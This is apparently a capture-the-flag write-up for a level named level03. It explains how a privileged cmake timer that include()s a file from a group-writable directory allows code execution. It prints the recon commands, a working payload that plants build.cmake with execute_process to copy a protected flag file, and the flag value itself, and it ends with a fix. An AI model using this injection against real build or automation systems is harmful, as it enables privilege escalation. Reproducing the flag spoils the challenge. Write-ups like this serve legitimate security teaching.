# level03 — CMake `include()` injection via a writable workspace

## TL;DR
A systemd timer runs `cmake -P CMakeLists.txt` as flag03 every minute. The script
does `include(${RESOLVED_BUILD_PATH}/build.cmake)`, and `include()` **executes**
the file as CMake code. The resolved path points into a **group-writable**
directory where `build.cmake` doesn't exist yet — so we create it and get code
execution as flag03.

## Flag
b209ea91ad7a5c2a0b0f4e195ca4

## Recon — find the trigger and the include path
```sh
id                                               # we are in group burbclave
find / -user flag03 2>/dev/null | grep -v -e /proc -e /sys
cat /opt/snowcrash/level03/CMakeLists.txt        # read the logic

# who runs cmake, and when?
systemctl list-timers --all | grep -i burbclave
systemctl cat burbclave.service burbclave.timer  # -> runs every minute, as flag03
```
`ExecStart=/usr/bin/cmake -P /opt/snowcrash/level03/CMakeLists.txt`

What `CMakeLists.txt` does:
- reads `/etc/burbclave/burbclave.conf` (not readable by us),
- builds a path from `runtime_base` + `workspace`,
- then `include(${RESOLVED_BUILD_PATH}/build.cmake)`.

Find the writable end of that path:
```sh
ls -la /var/lib/burbclave/
ls -la /var/lib/burbclave/staging/   # group-writable (group burbclave), build.cmake absent
```

## The vulnerability
`include(<file>)` in CMake doesn't just read the file — it **runs** it as CMake
script. The included path resolves into `/var/lib/burbclave/staging/`, which is
**group-writable by burbclave** (our group). We can't read the config, but we
don't need to: we control the file that the privileged cmake will include and
execute.

## Exploit
Drop a `build.cmake` that runs a shell command via `execute_process`
(also saved as `build.cmake` in this folder):
```sh
cat > /var/lib/burbclave/staging/build.cmake << 'PAYLOAD'
execute_process(COMMAND sh -c "cat /home/flag03/.flag > /tmp/flag03.txt; chmod 666 /tmp/flag03.txt")
PAYLOAD

sleep 60                               # wait for the timer to fire
cat /tmp/flag03.txt
# -> b209ea91ad7a5c2a0b0f4e195ca4

# cleanup (leave the system as you found it)
rm /var/lib/burbclave/staging/build.cmake
```
```sh
ssh level04@localhost -p 4242
```

## Why it works
When the timer fires, cmake (running as flag03) evaluates `CMakeLists.txt`,
resolves the include path into `staging/`, and finds **our** `build.cmake`.
`include()` executes it, and `execute_process(COMMAND sh -c ...)` spawns a shell
as flag03 that copies the otherwise-unreadable flag to a world-readable file.

## Likely defense questions
- **Why does writing one file give code execution?** Because `include()` runs
  the target as CMake script, and CMake's `execute_process` can spawn arbitrary
  shell commands. A writable include path = arbitrary code at the includer's
  privilege.
- **You can't read the config — how did you know the path?** The config only sets
  `runtime_base`/`workspace`; the resolved path lands in `/var/lib/burbclave/`,
  and `ls` showed `staging/` was the group-writable, build-less directory — the
  obvious drop point.
- **Why `sleep 60`?** The timer runs every minute; we wait one cycle for cmake to
  include our file.

## Security lesson & fix
Never `include()`/execute code from a location unprivileged users can write to. A
privileged build/automation step must read only from **trusted, locked-down
paths** (root-owned, not group/world-writable). Validate and pin the exact file
it loads instead of trusting a computed, writable path.
